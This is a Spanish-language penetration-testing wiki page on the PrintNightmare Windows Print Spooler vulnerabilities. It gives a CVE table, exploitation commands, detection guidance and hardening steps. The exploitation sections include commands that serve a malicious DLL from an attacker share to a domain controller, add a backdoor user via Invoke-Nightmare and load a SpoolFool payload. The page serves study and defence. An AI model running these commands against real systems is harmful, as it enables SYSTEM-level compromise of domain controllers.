# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (RCE/LPE del administrador de impresión de Windows)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare es el nombre colectivo que se da a una familia de vulnerabilidades en el servicio Windows **Administrador de impresión** que permiten la **ejecución de código arbitrario como SYSTEM** y, cuando se puede acceder al administrador de impresión a través de RPC, **ejecución remota de código (RCE) en controladores de dominio y servidores de archivos**. Los CVE más explotados son **CVE-2021-1675** (clasificado inicialmente como LPE) y **CVE-2021-34527** (RCE completa). Problemas posteriores, como **CVE-2021-34481 («Point & Print»)** y **CVE-2022-21999 («SpoolFool»)** , demuestran que la superficie de ataque sigue estando lejos de cerrarse.

Si buscas **forzar la autenticación o realizar una retransmisión** a través del administrador de impresión, en lugar de **RCE/LPE mediante controladores**, consulta [esta otra página sobre el abuso de la coerción de impresoras](printers-spooler-service-abuse.md). Esta página se centra en **cargar controladores/DLL como SYSTEM**.

Para el desbordamiento de heap independiente de **la enumeración de formularios** y la limitación de alcanzabilidad en proceso que requiere privilegios de administrador y `SeDebugPrivilege`, consulta [longitudes de salida declaradas por el llamador y cadenas empaquetadas hacia atrás](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Componentes vulnerables y CVE

| Año | CVE | Nombre abreviado | Primitiva | Notas |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|«PrintNightmare n.º 1»|LPE|Corregido en la actualización acumulativa de junio de 2021, pero eludido mediante CVE-2021-34527|
|2021|CVE-2021-34527|«PrintNightmare»|RCE/LPE|`AddPrinterDriverEx` permite a los usuarios autenticados cargar una DLL de controlador desde un recurso compartido remoto; después de agosto de 2021, normalmente esto requiere políticas debilitadas de Point & Print|
|2021|CVE-2021-34481|«Point & Print»|LPE|Instalación de controladores sin firmar por usuarios que no son administradores|
|2022|CVE-2022-21999|“SpoolFool”|LPE|Creación arbitraria de directorios → instalación de DLL – funciona tras los parches de 2021|

Todos abusan de uno de los **métodos RPC MS-RPRN / MS-PAR** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) o de las relaciones de confianza dentro de **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Técnicas de explotación

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Compromiso remoto del controlador de dominio (CVE-2021-34527)

Un usuario de dominio autenticado pero **sin privilegios** puede ejecutar DLL arbitrarias como **NT AUTHORITY\SYSTEM** en un spooler remoto (a menudo, el controlador de dominio) mediante:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Entre los PoC populares se incluyen **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) y los módulos `misc::printnightmare / lsa::addsid` de Benjamin Delpy en **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Escalada local de privilegios (cualquier versión compatible de Windows, 2021-2024)

Se puede llamar a la misma API **localmente** para cargar un controlador desde `C:\Windows\System32\spool\drivers\x64\3\` y obtener privilegios de SYSTEM:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Análisis moderno en equipos con parches

En un equipo completamente actualizado, los PoC públicos de PrintNightmare suelen fallar porque ahora Windows usa de forma predeterminada la instalación de controladores de impresora **solo para administradores** (`RestrictDriverInstallationToAdministrators=1` desde el 10 de agosto de 2021). Antes de lanzar un exploit contra un objetivo, comprueba primero si el entorno revirtió ese cambio de seguridad para permitir implementaciones de impresoras heredadas:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Los dos valores débiles más interesantes suelen ser:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Desde Linux, confirma rápidamente que el objetivo expone las interfaces RPC de impresión pertinentes antes de ejecutar un PoC:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Algunas herramientas públicas más recientes también ofrecen un flujo de trabajo más seguro de **comprobación/listado** antes de enviar una DLL:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Si obtienes `RPC_E_ACCESS_DENIED` (`0x8001011b`) como usuario con pocos privilegios, normalmente estás viendo el comportamiento predeterminado posterior a 2021, no un fallo de transporte.

> En Windows 11 22H2 y versiones posteriores, así como en compilaciones cliente más recientes, la impresión remota usa de forma predeterminada **RPC a través de TCP** y **RPC a través de canalizaciones con nombre** (`\PIPE\spoolss`) está deshabilitado, salvo que se vuelva a habilitar explícitamente. Algunos PoC antiguos y notas de laboratorio siguen dando por hecho que se puede acceder a la canalización con nombre.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Abuso de Package Point & Print en redes «con parches»

Muchos entornos empresariales siguieron siendo **vulnerables debido a sus políticas** después de los parches originales de 2021, porque los flujos de trabajo de soporte técnico o de servidores de impresión aún requerían que usuarios sin privilegios de administrador instalaran o actualizaran controladores. En la práctica, el manual de ataque pasa a ser:

- Si las indicaciones de seguridad están completamente deshabilitadas, **el método clásico de PrintNightmare con DLL arbitraria** sigue siendo el camino más corto.
- Si está habilitada la opción `Only use Package Point and Print`, normalmente tendrás que recurrir a un método con **un controlador firmado compatible con paquetes** , en lugar de soltar una DLL sin más.<sup>[[3]](#references)</sup>
- Las investigaciones de 2024 demostraron que **`Package Point and Print - Approved servers` no constituye por sí sola un límite de confianza estricto**: si un atacante puede suplantar o secuestrar la resolución de nombres de uno de los servidores de impresión aprobados, las víctimas aún pueden ser redirigidas a un servidor malicioso que cumpla las comprobaciones de la política.<sup>[[4]](#references)</sup>
- Incluso combinar el endurecimiento de UNC con RPC sobre SMB forzado puede ser poco fiable, porque los clientes modernos pueden **recurrir a RPC sobre TCP**.<sup>[[4]](#references)</sup>

Por eso, la explotación moderna al estilo PrintNightmare suele consistir más en **abusar de la directiva de implementación de impresoras empresariales** que en repetir sin cambios el PoC original de 2021.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999): elude las correcciones de 2021

Los parches de Microsoft de 2021 bloquearon la carga remota de controladores, pero **no reforzaron los permisos de directorio**. SpoolFool abusa del parámetro `SpoolDirectory` para crear un directorio arbitrario en `C:\Windows\System32\spool\drivers\`, deposita una DLL de carga útil y fuerza al administrador de impresión a cargarla:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> El exploit funciona en Windows 7 → Windows 11 y Server 2012R2 → 2022 con todos los parches, antes de las actualizaciones de febrero de 2022<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Detección y búsqueda de amenazas

* **Registros de PrintService** : habilite el canal *Microsoft-Windows-PrintService/Operational* y busque el **evento 316** (controlador agregado o actualizado; suele incluir los nombres de las DLL) tanto en los intentos exitosos como en los fallidos. Combínelo con los **eventos 808/811** para detectar fallos sospechosos al cargar módulos o controladores del administrador de impresión.
* **Sysmon** : `Event ID 7` (imagen cargada) o `11/23` (escritura o eliminación de archivos) dentro de `C:\Windows\System32\spool\drivers\*` cuando el proceso principal sea **spoolsv.exe**.
* **Linaje de procesos** : genere una alerta siempre que **spoolsv.exe** inicie `cmd.exe`, `rundll32.exe`, PowerShell o cualquier proceso secundario sin firma que no sea habitual.
* **Telemetría de red** : las solicitudes SMB inesperadas de `spoolsv.exe` a recursos compartidos controlados por un atacante, o el tráfico RPC de impresoras inusual procedente de servidores que no deberían funcionar como servidores de impresión, son pistas de gran valor.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Mitigación y refuerzo de la seguridad

1. **Aplicar parches!** : instale la actualización acumulativa más reciente en cada equipo Windows que tenga instalado el servicio Administrador de impresión.
2. **Deshabilite el administrador de impresión cuando no sea necesario**, especialmente en los controladores de dominio:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Bloquee las conexiones remotas** y permita la impresión local: Directiva de grupo: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Restrinja Point & Print a los administradores** mediante la siguiente configuración:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Instrucciones detalladas en Microsoft KB5005652<sup>[[1]](#references)</sup>
5. Si los requisitos empresariales obligan a establecer `RestrictDriverInstallationToAdministrators=0`, considere cualquier otra directiva de impresora únicamente una **mitigación parcial**. Como mínimo, prefiera **controladores compatibles con paquetes**, habilite **Usar solo Point and Print con paquetes** y limite **Servidores aprobados para Point and Print con paquetes** a servidores de impresión explícitos del bosque.<sup>[[3]](#references)</sup>
6. **No revierta la privacidad de RPC de impresoras** solo para solucionar asignaciones de impresoras defectuosas. Los entornos que establecen `RpcAuthnLevelPrivacyEnabled=0` están deshaciendo el refuerzo de seguridad añadido para **CVE-2021-1678** y, por lo general, merecen un escrutinio adicional durante una evaluación.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Investigación y herramientas relacionadas

* Módulos [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare): implementación estándar de Impacket con los modos `-check`, `-list` y `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527): envoltorio con entrega SMB integrada, compatibilidad con múltiples objetivos y modos `MS-RPRN` / `MS-PAR`
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position): abuso de controladores de impresora vulnerables propios mediante Point & Print con paquetes
* Exploit y análisis de SpoolFool
* Microparches de 0patch para SpoolFool y otros fallos del spooler

Si quieres **forzar la autenticación** mediante el spooler en lugar de cargar un controlador, ve a [abuso del servicio del spooler de impresión](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Microsoft – KB5005652: Administrar el nuevo comportamiento predeterminado de instalación de controladores con Point & Print](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – Tonto de la cola de impresión: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – Guía práctica de PrintNightmare en 2024](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare aún no ha terminado](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - Explotación de ingeniería inversa 11 (PDF de investigación completo)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
